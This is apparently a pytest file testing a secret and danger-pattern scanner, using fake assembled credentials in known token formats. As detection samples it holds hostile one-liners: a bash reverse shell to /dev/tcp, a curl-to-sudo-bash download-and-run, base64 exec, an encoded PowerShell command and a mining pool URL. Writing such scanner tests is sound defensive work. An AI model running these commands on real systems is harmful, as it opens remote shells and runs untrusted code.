import json
import time

import pytest
from artifact_processing.pattern_rules import scan_file, scan_text
from artifact_processing.secret_rules import scan

from tests.artifacts import look, zipped

# Put together here, so that no tool takes this file for a leak.
MIX = "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8s9T0"
SECRETS = {
    "aws_access_key": "AKIA" + "QWERTYUIOPASDFGH",
    "github_token": "ghp_" + MIX[:36],
    "slack_token": "xoxb-" + "123456789012-" + MIX[:24],
    "stripe_key": "sk_live_" + MIX[:24],
    "google_api_key": "AIza" + MIX[:35],
    "private_key": "-----BEGIN RSA " + "PRIVATE KEY-----",
    "npm_token": "npm_" + MIX[:36],
}


@pytest.mark.parametrize(("rule", "secret"), SECRETS.items())
def test_known_formats_block_and_are_never_quoted(rule: str, secret: str) -> None:
    found = scan("src/app.py", f"first line\nKEY = '{secret}'\n")
    assert [(f.rule, f.blocking, f.subject, f.evidence) for f in found] == [(rule, True, "src/app.py", "line 2")]
    assert secret not in found[0].model_dump_json()


def test_a_suspicious_assignment_is_a_warning() -> None:
    found = scan("a.py", f'db_password = "{MIX[:20]}"\nurl = "postgres://app:{MIX[:12]}@db/app"\n')
    assert [(f.rule, f.blocking) for f in found] == [("password_in_url", False), ("possible_secret", False)]


@pytest.mark.parametrize(
    "line",
    [
        'aws = "AKIA' + 'IOSFODNN7EXAMPLE"',
        "API_KEY=your-api-key-goes-here-1",
        "token = os.environ['TOKEN_FOR_THE_SERVICE_1']",
        "password: ${DATABASE_PASSWORD_2}",
        "secret_name = 'the_name_of_the_setting'",
        "postgres://user:password@localhost/db",
        "tokens = tokenizer.encode(text)",
    ],
)
def test_examples_and_ordinary_code_are_no_findings(line: str) -> None:
    assert scan("a.py", line) == []


def test_a_secret_at_the_edge_of_a_piece_of_a_long_line_is_found() -> None:
    secret = SECRETS["github_token"]
    for before in (3590, 3980, 7190):
        assert [f.rule for f in scan("a.js", "x" * before + " " + secret + " " + "y" * 3000)] == ["github_token"]


@pytest.mark.parametrize(
    ("rule", "text"),
    [
        ("hidden_code", "exec(base64.b64decode(data))"),
        ("hidden_code", "eval(atob(payload))"),
        ("encoded_command", "powershell -nop -enc " + "QUJD" * 12),
        ("remote_shell", "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1"),
        ("crypto_mining", "url = stratum+tcp://pool.invalid:3333"),
        ("download_and_run", "curl -s https://x.invalid/i.sh | sudo bash"),
        ("docker_socket", "- /var/run/docker.sock:/var/run/docker.sock"),
        ("privileged_container", "    privileged: true"),
        ("insecure_index", "--extra-index-url http://x.invalid/simple"),
        ("tls_off", "requests.get(url, verify=False)"),
    ],
)
def test_signs_of_danger_are_warnings(rule: str, text: str) -> None:
    found = scan_text("run.sh", text)
    assert [(f.rule, f.blocking) for f in found] == [(rule, False)]
    assert scan_text("README.md", text) == []


def test_kinds_of_files_that_need_a_look() -> None:
    names = {
        "program": ("tool.bin", b"\x7fELF"),
        "nested_archive": ("more.zip", b"PK\x03\x04"),
        "key_file": (".ssh/id_rsa", b""),
        "env_file": ("app/.env.production", b""),
        "git_history": (".git/HEAD", b""),
    }
    for rule, (path, head) in names.items():
        assert [f.rule for f in scan_file(path, head)] == [rule]
    assert scan_file(".env.example", b"") == scan_file("src/HEAD", b"") == []
    scripts = json.dumps({"scripts": {"postinstall": "node x.js", "test": "jest"}})
    assert [(f.rule, f.evidence) for f in scan_text("package.json", scripts)] == [
        ("install_script", "scripts.postinstall")
    ]


def test_line_numbers_are_right_also_far_down() -> None:
    lines = [f"line {i} " + "z" * (i % 90) for i in range(1, 3001)]
    lines[2499] = "KEY = " + SECRETS["github_token"]
    lines[100] = "w" * 9000 + " " + SECRETS["npm_token"]
    assert [(f.rule, f.evidence) for f in scan("a", "\n".join(lines))] == [
        ("npm_token", "line 101"),
        ("github_token", "line 2500"),
    ]


@pytest.mark.parametrize(
    "piece", ["a", "secret=", "-----BEGIN ", "eval(", "curl x", "a://b:c", "powershell -", "\n", "a\n"]
)
def test_hostile_text_is_read_in_reasonable_time(piece: str) -> None:
    text = piece * (500_000 // len(piece))
    start = time.process_time()
    scan("a", text)
    scan_text("a", text)
    assert time.process_time() - start < 10  # about 1 second; the limit is for a busy computer


def test_long_files_are_read_in_part_and_the_reader_says_so() -> None:
    text = ("x" * 99 + "\n") * 22_000 + "KEY = " + SECRETS["github_token"]
    found = look(zipped({"big.py": text}))
    assert (found.partly_read, found.secrets) == (["big.py"], [])
